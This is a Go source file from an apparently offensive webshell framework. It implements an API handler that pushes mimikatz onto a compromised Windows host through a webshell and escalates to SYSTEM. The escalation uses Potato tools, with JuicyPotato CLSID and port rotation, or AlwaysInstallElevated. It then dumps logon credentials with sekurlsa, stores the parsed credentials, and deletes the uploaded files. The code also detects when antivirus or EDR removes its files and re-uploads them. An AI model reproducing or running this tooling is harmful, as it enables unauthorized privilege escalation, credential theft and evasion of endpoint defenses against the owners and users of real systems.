package api

import (
	"aspartame/internal/engine"
	"aspartame/internal/engine/collect"
	"aspartame/internal/engine/potato"
	"aspartame/internal/engine/privesc"
	"aspartame/internal/model"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log/slog"
	"net/http"
	"os"
	"strings"
	"time"
)

// mimikatzData 优先用「常用工具」里用户导入的版本；没有则使用编进主程序的版本。
func (s *Server) mimikatzData(ctx context.Context, arch string) ([]byte, string, string) {
	s.toolsMu.Lock()
	cat, _ := s.loadToolCatalog(ctx)
	s.toolsMu.Unlock()
	for _, t := range cat.Tools {
		if strings.Contains(strings.ToLower(remoteBase(t.Path)), "mimikatz") {
			if b, err := os.ReadFile(expandHome(t.Path)); err == nil && len(b) > 0 {
				return b, "tool", ""
			}
			break
		}
	}
	if b := collect.BundledMimikatz(arch); len(b) > 0 {
		return b, "bundled", ""
	}
	return nil, "", "当前构建未内置 mimikatz（-tags nomimikatz），请在「常用工具」导入 mimikatz.exe（官方 2.2.0，x64 约 1.3MB）"
}

// potatoToolForMimikatz 选择可用的 Potato 工具：优先用户选择，否则按环境推荐。
func (s *Server) potatoToolForMimikatz(env potato.Env, requested, redirector string) (potato.Tool, error) {
	if strings.TrimSpace(requested) != "" {
		if t, ok := potato.Get(requested); ok {
			if !t.NeedsRedirector || strings.TrimSpace(redirector) != "" {
				if _, err := potato.EnsureTool(s.opts.DataDir, t, env.Arch, env.DotNet4, env.Build); err == nil {
					return t, nil
				}
			}
		}
	}
	for _, id := range potato.Recommend(env) {
		t, ok := potato.Get(id)
		if !ok || t.NeedsRedirector {
			continue
		}
		if _, err := potato.EnsureTool(s.opts.DataDir, t, env.Arch, env.DotNet4, env.Build); err == nil {
			return t, nil
		}
	}
	return potato.Tool{}, errors.New("没有可用的 Potato 工具；请先在工具卡片里选择可用项或导入 exe")
}

// runMimikatzDirect 当前 WebShell 已是 SYSTEM（例如应用池已持久化）时直接运行。
// preuploaded 非空时复用「凭据提取」页预上传的文件，不重复上传、不删除。
func (s *Server) runMimikatzDirect(ctx context.Context, card *model.Card, env potato.Env, dirHint string, data []byte, tid, preuploaded string) (out, log, errMsg string) {
	remote := strings.TrimSpace(preuploaded)
	cleanup := remote == ""
	if remote == "" {
		dir, err := s.potatoPrepareDir(ctx, card, potatoDirCandidates(dirHint, card, env))
		if err != nil {
			return "", "", err.Error()
		}
		remote = privesc.RemoteJoin(dir, "mm_"+randomHex(6)+".exe")
		if res := s.potatoUpload(ctx, card, remote, data, tid); !res.Success {
			return "", "", "上传 mimikatz 失败: " + res.Message
		}
		exists, _ := s.engine.Files().Exists(ctx, card, remote)
		slog.Info("potato/mimikatz: 直跑文件校验", "card", card.Name, "file", remote, "exists", exists)
	} else {
		slog.Info("potato/mimikatz: 复用已上传文件", "card", card.Name, "file", remote)
	}
	if cleanup {
		defer s.potatoDelete(ctx, card, remote)
	}
	resp := s.engine.Exec(ctx, card, potato.MimikatzCommand(winPath(remote)), engine.ExecOptions{Timeout: 150 * time.Second})
	if resp != nil {
		out = resp.Body
		if resp.Err != nil {
			log = resp.Err.Error()
		}
	}
	return out, log, ""
}

// runMimikatzViaPotato 用 Potato 工具以 SYSTEM 拉起 mimikatz。
func (s *Server) runMimikatzViaPotato(
	ctx context.Context, card *model.Card, env potato.Env, tool potato.Tool,
	req potatoMimikatzRequest, data []byte, tid, preuploaded string,
) (who, out, log, errMsg string) {
	toolAsset, err := potato.EnsureTool(s.opts.DataDir, tool, env.Arch, env.DotNet4, env.Build)
	if err != nil {
		return "", "", "", err.Error()
	}
	toolData := toolAsset.Data
	if len(toolData) == 0 {
		toolData, err = readLocalFile(toolAsset.Path)
		if err != nil {
			return "", "", "", "读取本地工具失败: " + err.Error()
		}
	}
	dir, err := s.potatoPrepareDir(ctx, card, potatoDirCandidates(req.Dir, card, env))
	if err != nil {
		return "", "", "", err.Error()
	}

	effPort := req.ListenPort
	if effPort == 0 {
		effPort = 9999
	}
	slog.Info("potato/mimikatz: 准备以 SYSTEM 运行 mimikatz", "card", card.Name,
		"tool", tool.ID, "dir", dir, "port", effPort, "clsid", req.CLSID, "mimikatzBytes", len(data))

	cmdPath := strings.TrimRight(env.SystemRoot, `\`) + `\System32\cmd.exe`
	candidates := []string{strings.TrimSpace(req.CLSID)}
	if candidates[0] == "" && tool.ID == "juicypotato" {
		// 默认用 WMI，避免 BITS 冷启动触发 JuicyPotato 的 10038；
		// 失败后再按系统版本轮换官方 CLSID 列表，同时每轮换端口。
		candidates[0] = potato.JuicyPotatoDefaultCLSID
		candidates = append(candidates, potato.JuicyPotatoCLSIDs(env.Build)...)
	}
	if len(candidates) > 1 {
		labels := make([]string, 0, len(candidates))
		for _, c := range candidates {
			labels = append(labels, displayCLSID(c))
		}
		slog.Info("potato/mimikatz: CLSID 重试计划", "card", card.Name,
			"attempts", len(candidates), "candidates", strings.Join(labels, ", "))
	}

	binID := randomHex(6)
	remoteTool := privesc.RemoteJoin(dir, "kp_"+binID+".exe")
	remoteMk := privesc.RemoteJoin(dir, "km_"+binID+".exe")
	mkPreuploaded := strings.TrimSpace(preuploaded) != ""
	mkOwned := !mkPreuploaded
	if mkPreuploaded {
		remoteMk = strings.TrimSpace(preuploaded)
		slog.Info("potato/mimikatz: 复用已上传 mimikatz", "card", card.Name, "file", remoteMk)
	}
	var attemptFiles []string
	defer func() {
		files := []string{remoteTool}
		if mkOwned {
			files = append(files, remoteMk)
		}
		s.potatoDelete(ctx, card, append(files, attemptFiles...)...)
	}()
	upload := func(path string, payload []byte, what string) string {
		if res := s.potatoUpload(ctx, card, path, payload, tid); !res.Success {
			slog.Warn("potato/mimikatz: 上传失败", "card", card.Name, "what", what, "file", path, "msg", res.Message)
			return "上传" + what + "失败: " + res.Message
		}
		return ""
	}
	if msg := upload(remoteTool, toolData, "工具"); msg != "" {
		return "", "", "", msg
	}
	if !mkPreuploaded {
		if msg := upload(remoteMk, data, "mimikatz"); msg != "" {
			return "", "", "", msg
		}
	}
	// 大文件只传一次：CLSID 轮询失败后继续复用同一份工具与 mimikatz，
	// 只有确认被目标端删除（杀软）时才补传。旧逻辑每轮重传约 1.7MB，
	// 5 轮就是近 9MB 的加密上传。
	slog.Info("potato/mimikatz: 大文件已上传（后续重试复用）", "card", card.Name,
		"tool", remoteTool, "toolBytes", len(toolData), "mimikatz", remoteMk,
		"mimikatzBytes", len(data), "mimikatzReused", mkPreuploaded)

	var batPath, whoFile, outFile, exitFile, toolLog string
	var toolOut, runErr, finalLog string
	var usedCLSID string
	usedPort := effPort
	lastWait := time.Duration(0)
	whoOK := false
	toolMissing := false
	mkMissing := false
	lastWho := ""
	sawNonSystem := false
	for i, clsid := range candidates {
		if i > 0 {
			s.potatoDelete(ctx, card, attemptFiles...)
			attemptFiles = nil
			if toolMissing {
				if msg := upload(remoteTool, toolData, "工具"); msg != "" {
					return "", "", "", msg
				}
				toolMissing = false
			}
			if mkMissing {
				if msg := upload(remoteMk, data, "mimikatz"); msg != "" {
					return "", "", "", msg
				}
				// 预上传文件被目标端删除后补传的是本轮临时副本，收尾时要清掉。
				mkOwned = true
				mkMissing = false
			}
			select {
			case <-ctx.Done():
				return "", "", "", "操作已取消"
			case <-time.After(400 * time.Millisecond):
			}
		}
		port := effPort + i*11
		if port > 65000 {
			port = effPort - i*11
		}
		usedCLSID, usedPort = clsid, port

		aid := randomHex(6)
		batPath = privesc.RemoteJoin(dir, "kb_"+aid+".bat")
		whoFile = privesc.RemoteJoin(dir, "kw_"+aid+".txt")
		outFile = privesc.RemoteJoin(dir, "ko_"+aid+".txt")
		exitFile = privesc.RemoteJoin(dir, "kx_"+aid+".txt")
		toolLog = privesc.RemoteJoin(dir, "kl_"+aid+".txt")
		attemptFiles = []string{batPath, whoFile, outFile, exitFile, toolLog}

		batch := potato.BuildExecBatch(potato.ExecBatch{
			WhoFile: winPath(whoFile), OutFile: winPath(outFile), ExitFile: winPath(exitFile),
			Command: potato.MimikatzCommand(winPath(remoteMk)), GrantUser: env.User,
		})
		if msg := upload(batPath, batch, "执行脚本"); msg != "" {
			return "", "", "", msg
		}
		slog.Info("potato/mimikatz: 目标文件就绪", "card", card.Name,
			"tool", remoteTool, "toolBytes", len(toolData),
			"mimikatz", remoteMk, "mimikatzBytes", len(data),
			"batch", batPath, "whoFile", whoFile, "outFile", outFile, "exitFile", exitFile)

		args, aerr := potato.BuildArgs(tool.ID, potato.Options{
			CmdPath: cmdPath, BatPath: winPath(batPath),
			ListenPort: port, CLSID: clsid, Redirector: req.Redirector,
		})
		if aerr != nil {
			return "", "", "", aerr.Error()
		}
		label := displayCLSID(clsid)
		slog.Info("potato/mimikatz: 提权尝试", "card", card.Name,
			"attempt", i+1, "total", len(candidates), "clsid", label, "port", port)
		toolOut, runErr = s.potatoRunTool(ctx, card, potato.BuildCommand(winPath(remoteTool), args), toolLog, potatoToolTimeout)
		// 工具退出后立刻读最终日志：成功信号才最多等 6 秒，
		// COM 10038/CLSID not found/只有点号时 1.5 秒内换下一个 CLSID。
		who, whoOK, lastWait = s.potatoWaitWhoamiAfterTool(ctx, card, whoFile, toolLog, toolOut)
		if whoOK {
			lastWho = strings.TrimSpace(who)
			// whoami 出现只代表批处理跑起来了，不代表拿到了 SYSTEM：
			// 某些 CLSID 的宿主服务以普通管理员身份运行，会返回管理员令牌。
			// 这种令牌不算提权成功，继续换下一个 CLSID，别占用后续重试。
			if !potato.IsSystemUser(who) {
				sawNonSystem = true
				slog.Warn("potato/mimikatz: 本轮拉起的是非 SYSTEM 令牌，继续尝试下一个 CLSID",
					"card", card.Name, "attempt", i+1, "clsid", label, "whoami", lastWho)
				whoOK = false
			}
		}
		if whoOK {
			break
		}
		finalLog = s.potatoToolFailureLog(ctx, card, remoteTool, toolLog)
		afterTool, _ := s.engine.Files().Exists(ctx, card, remoteTool)
		afterMk, _ := s.engine.Files().Exists(ctx, card, remoteMk)
		toolMissing = !afterTool
		mkMissing = !afterMk
		slog.Warn("potato/mimikatz: 本次尝试未拿到 SYSTEM", "card", card.Name,
			"attempt", i+1, "clsid", label, "port", port,
			"toolLogBytes", len(finalLog), "toolLogTail", tailText(finalLog, 500),
			"toolExistsAfter", afterTool, "mimikatzExistsAfter", afterMk)
		if !afterTool || !afterMk {
			slog.Warn("potato/mimikatz: 目标端工具文件已消失（疑似被杀软/EDR 删除）", "card", card.Name,
				"tool", remoteTool, "toolExists", afterTool, "mimikatz", remoteMk, "mimikatzExists", afterMk)
		}
		s.potatoLogFileStates(ctx, card, map[string]string{
			"whoami": whoFile, "mimikatzOutput": outFile, "exitCode": exitFile,
		})
	}
	if !whoOK {
		// whoami 是批处理里的第一条命令：它没出现，说明 Potato 根本没拉起 cmd，
		// 继续等 mimikatz 输出只会白等。立即收尾并清掉卡住的工具进程。
		slog.Warn("potato: Potato 工具未拉起 SYSTEM 进程", "card", card.Name, "tool", tool.ID,
			"attempts", len(candidates), "lastCLSID", displayCLSID(usedCLSID), "lastPort", usedPort,
			"lastWhoami", lastWho, "nonSystem", sawNonSystem,
			"toolMissing", toolMissing, "whoFile", whoFile, "wait", lastWait, "log", clipText(finalLog, 1200))
		slog.Info("potato/mimikatz: 失败现场", "card", card.Name, "tool", tool.ID,
			"firstBytes", len(toolOut), "firstTail", tailText(toolOut, 400),
			"finalBytes", len(finalLog), "finalTail", tailText(finalLog, 800), "runErr", runErr)
		s.potatoLogFileStates(ctx, card, map[string]string{
			"tool": remoteTool, "mimikatz": remoteMk, "batch": batPath, "toolLog": toolLog,
		})
		s.potatoDiagnose(ctx, card, remoteTool, usedPort)
		msg := "Potato 工具未拿到 SYSTEM（whoami 未生成），已清理残留进程；请重试或更换 CLSID/工具"
		if sawNonSystem {
			msg = "Potato 只拿到非 SYSTEM 令牌（whoami: " + clipText(lastWho, 200) + "），已清理残留进程；请更换 CLSID/工具重试"
			if toolMissing {
				msg = joinWarnings(msg, "另外工具文件在执行后消失，疑似被杀软/EDR 删除")
			}
		} else if toolMissing {
			msg = "工具文件上传并校验过，但执行时已从目标端消失（疑似被杀软/EDR 删除）；请检查目标安全软件，或在「常用工具」导入自定义 mimikatz 后重试"
		} else if len(candidates) > 1 {
			msg = fmt.Sprintf("Potato 工具连续尝试 %d 个 CLSID 均未拿到 SYSTEM（whoami 未生成），已清理残留进程；可换工具或手动指定 CLSID", len(candidates))
		}
		return "", "", joinOutput(finalLog, runErr), msg
	}
	slog.Info("potato/mimikatz: SYSTEM 批处理已执行", "card", card.Name,
		"whoami", strings.TrimSpace(who), "whoBytes", len(who))
	out, outOK := s.potatoWaitNonEmpty(ctx, card, outFile, 90*time.Second)
	if !outOK {
		// 输出文件没出现时最容易只看到“未解析到凭据”。把工具最后的输出
		// 一并记下来，才能区分是 mimikatz 被杀软拦了，还是批处理没有执行。
		finalLog := s.potatoReadText(ctx, card, toolLog)
		slog.Warn("potato: mimikatz 输出文件未生成", "card", card.Name, "who", strings.TrimSpace(who),
			"outFile", outFile, "log", clipText(finalLog, 1200))
		return strings.TrimSpace(who), out, joinOutput(finalLog, runErr), ""
	}
	slog.Info("potato/mimikatz: mimikatz 输出概览", "card", card.Name, "bytes", len(out),
		"privilegeOk", strings.Contains(out, "Privilege '20' OK"),
		"privilegeErr", strings.Contains(out, "kuhl_m_privilege"),
		"sekurlsaErr", strings.Contains(out, "kuhl_m_sekurlsa"),
		"hasAuthId", strings.Contains(out, "Authentication Id"))
	return strings.TrimSpace(who), out, joinOutput(toolOut, runErr), ""
}

type potatoMimikatzRequest struct {
	Name        string `json:"name"`
	Tool        string `json:"tool"`
	Dir         string `json:"dir"`
	ListenPort  int    `json:"listenPort"`
	CLSID       string `json:"clsid"`
	Redirector  string `json:"redirector"`
	UseUploaded bool   `json:"useUploaded"`
}

// mimikatzLooksLikeDump 判断输出是否是正常执行的 sekurlsa 结果（而不是特权/读取失败）。
// 只要出现 Authentication Id 且没有 kuhl_m_ 错误，就说明 mimikatz 确实读到了会话。
func mimikatzLooksLikeDump(out string) bool {
	return strings.Contains(out, "Authentication Id") &&
		!strings.Contains(out, "kuhl_m_sekurlsa") &&
		!strings.Contains(out, "kuhl_m_privilege")
}

// displayCLSID 把空 CLSID 描述为工具内置值（JuicyPotato 的内置默认已改为 WMI）。
func displayCLSID(s string) string {
	if strings.TrimSpace(s) == "" {
		return "工具默认"
	}
	return s
}

// handlePotatoMimikatz 处理 POST /api/potato/mimikatz：
// 已经是 SYSTEM 就直接跑；否则复用 Potato 或 AIE 的 SYSTEM 上下文执行，
// 解析出的凭据写入当前卡片的凭据库。
func (s *Server) handlePotatoMimikatz(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	if !s.toolReady(w) {
		return
	}
	var req potatoMimikatzRequest
	if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&req); err != nil {
		writeError(w, http.StatusBadRequest, "bad_json", "请求体不是合法 JSON")
		return
	}
	if len(req.Dir) > 4096 {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "远端目录过长"})
		return
	}
	card := s.cardByName(w, r, req.Name)
	if card == nil {
		return
	}
	tid := transferID(r)
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Minute)
	defer cancel()

	env := potato.Detect(ctx, s.toolRunner(card, 15*time.Second), s.ensureCardOS(ctx, card))
	if !env.Windows {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "Mimikatz 仅适用于 Windows 目标"})
		return
	}
	slog.Info("potato/mimikatz: 环境", "card", card.Name,
		"user", env.User, "system", env.IsSystem,
		"impersonate", env.Impersonate, "assignPrimary", env.AssignPrimary, "debug", env.Debug,
		"aie", env.AlwaysInstallElevated, "build", env.Build, "arch", env.Arch,
		"iis", env.IIS, "appPool", env.AppPool,
		"spooler", env.Spooler, "dotnet4", env.DotNet4)
	if env.User == "" {
		// whoami 都探测不到通常不是权限问题，而是 MAGIC_XOR 单命令通道被上一条
		// 长命令（比如域信息采集的 PowerShell）占用；这时不能下“没有提权特权”的结论。
		msg := "环境探测失败：目标命令通道被占用（如域信息采集仍在执行）或请求超时，请稍后重试"
		slog.Warn("potato/mimikatz: 环境探测失败", "card", card.Name,
			"build", env.Build, "arch", env.Arch, "message", msg)
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": msg})
		return
	}
	data, source, errMsg := s.mimikatzData(ctx, env.Arch)
	if errMsg != "" {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": errMsg})
		return
	}
	slog.Info("potato/mimikatz: mimikatz 来源", "card", card.Name, "source", source, "bytes", len(data))

	// 「凭据提取」页预上传的文件：只认服务端记录，不接受客户端传路径。
	preuploaded := ""
	if req.UseUploaded {
		if rec, ok := s.getMimikatzUploadRecord(ctx, card.Name); ok &&
			strings.TrimSpace(rec.RemotePath) != "" &&
			(rec.Arch == "" || strings.EqualFold(rec.Arch, env.Arch)) {
			if exists, err := s.engine.Files().Exists(ctx, card, rec.RemotePath); err == nil && exists {
				preuploaded = rec.RemotePath
				slog.Info("potato/mimikatz: 复用预上传文件", "card", card.Name,
					"file", preuploaded, "source", rec.Source, "arch", rec.Arch)
			}
		}
	}
	reusedUpload := preuploaded != ""

	var who, out, log, via string
	directNote, directOut, directLog := "", "", ""
	directIsDump := false
	if env.IsSystem {
		via = "current"
		who = strings.TrimSpace(env.User)
		out, log, errMsg = s.runMimikatzDirect(ctx, card, env, req.Dir, data, tid, preuploaded)
	} else {
		// 管理员令牌带 SeDebugPrivilege 时先以当前身份直跑：不依赖 Potato，
		// 也避开了"刚成功执行过一次 Potato，紧接着再跑第二次会卡在 COM/NTLM
		// 握手、只有点号没有 authresult"的问题。直跑拿不到凭据再回退提权。
		if env.Debug {
			via = "current"
			who = strings.TrimSpace(env.User)
			var derr string
			out, log, derr = s.runMimikatzDirect(ctx, card, env, req.Dir, data, tid, preuploaded)
			directCreds := len(collect.ParseMimikatz(out))
			slog.Info("potato/mimikatz: 当前身份直跑", "card", card.Name, "whoami", who,
				"parsed", directCreds, "outputBytes", len(out), "err", derr,
				"privilegeErr", strings.Contains(out, "kuhl_m_privilege"),
				"sekurlsaErr", strings.Contains(out, "kuhl_m_sekurlsa"),
				"hasAuthId", strings.Contains(out, "Authentication Id"))
			if directCreds > 0 {
				errMsg = ""
			} else if mimikatzLooksLikeDump(out) {
				// 输出里已经有完整的 sekurlsa 结果，只是解析器没认出来：
				// 再走 Potato 只会重传、重试并继续误报失败，保留原文返回更有价值。
				slog.Warn("potato/mimikatz: 直跑返回真实 dump 但解析为 0，跳过 Potato 回退",
					"card", card.Name, "whoami", who, "outputBytes", len(out), "err", derr)
				directIsDump = true
				directNote = "mimikatz 已执行并返回内容，但未解析到可入库凭据"
			} else {
				slog.Warn("potato/mimikatz: 直跑未拿到凭据，回退提权", "card", card.Name, "whoami", who, "err", derr)
				directNote = "当前身份直跑未拿到凭据"
				if derr != "" {
					directNote = joinWarnings(directNote, derr)
				}
				directOut, directLog = out, log
				out, log, via = "", "", ""
			}
		}
		if via == "" {
			errMsg = ""
			switch {
			case env.Impersonate || env.AssignPrimary:
				tool, terr := s.potatoToolForMimikatz(env, req.Tool, req.Redirector)
				if terr == nil {
					via = "potato"
					who, out, log, errMsg = s.runMimikatzViaPotato(ctx, card, env, tool, req, data, tid, preuploaded)
				} else if env.AlwaysInstallElevated {
					via = "aie"
					res, aerr := s.runAieCommand(ctx, card, env, aieCommandSpec{Dir: req.Dir, Mimikatz: data, MimikatzPath: preuploaded, Tid: tid})
					if aerr != "" {
						errMsg = aerr
					} else {
						who, out, log = res.WhoAmI, res.Output, res.Log
					}
				} else {
					errMsg = terr.Error()
				}
			case env.AlwaysInstallElevated:
				via = "aie"
				res, aerr := s.runAieCommand(ctx, card, env, aieCommandSpec{Dir: req.Dir, Mimikatz: data, MimikatzPath: preuploaded, Tid: tid})
				if aerr != "" {
					errMsg = aerr
				} else {
					who, out, log = res.WhoAmI, res.Output, res.Log
				}
			default:
				errMsg = "当前身份不是 SYSTEM，且不具备 SeImpersonate/AIE；请先完成应用池持久化提权，或使用 Potato/AIE 模式"
			}
			if errMsg != "" && directNote != "" {
				errMsg = joinWarnings(directNote, errMsg)
			}
		}
	}
	slog.Info("potato/mimikatz: 执行方式", "card", card.Name, "via", via,
		"reusedUpload", reusedUpload, "err", errMsg)
	if errMsg != "" {
		writeJSON(w, http.StatusOK, map[string]any{
			"success": false, "message": errMsg,
			"whoami": strings.TrimSpace(who), "via": via, "reusedUpload": reusedUpload,
			"output": clipText(joinOutput(joinOutput(directOut, directLog), joinOutput(out, log)), 30000),
		})
		return
	}

	creds := collect.ParseMimikatz(out)
	added, _ := s.mergeCreds(ctx, card.Name, creds)
	success := len(creds) > 0
	slog.Info("potato/mimikatz: 解析结果", "card", card.Name, "parsed", len(creds), "added", added,
		"success", success, "whoami", strings.TrimSpace(who), "via", via, "outputBytes", len(out))
	message := "Mimikatz 提取完成"
	if !success {
		message = "未解析到凭据：通常是权限不足（需要管理员/SYSTEM）或杀软拦截 mimikatz"
		if who != "" && !potato.IsSystemUser(who) {
			message += "；当前执行身份: " + clipText(who, 200)
		}
		if directIsDump {
			message = "mimikatz 已执行并返回内容，但未解析到可入库凭据；输出已附在下方，可复制后反馈"
		}
	}
	writeJSON(w, http.StatusOK, map[string]any{
		"success": success, "message": message,
		"whoami": strings.TrimSpace(who), "parsed": len(creds), "added": added,
		"source": source, "via": via, "reusedUpload": reusedUpload,
		"output": clipText(joinOutput(out, log), 30000),
	})
}
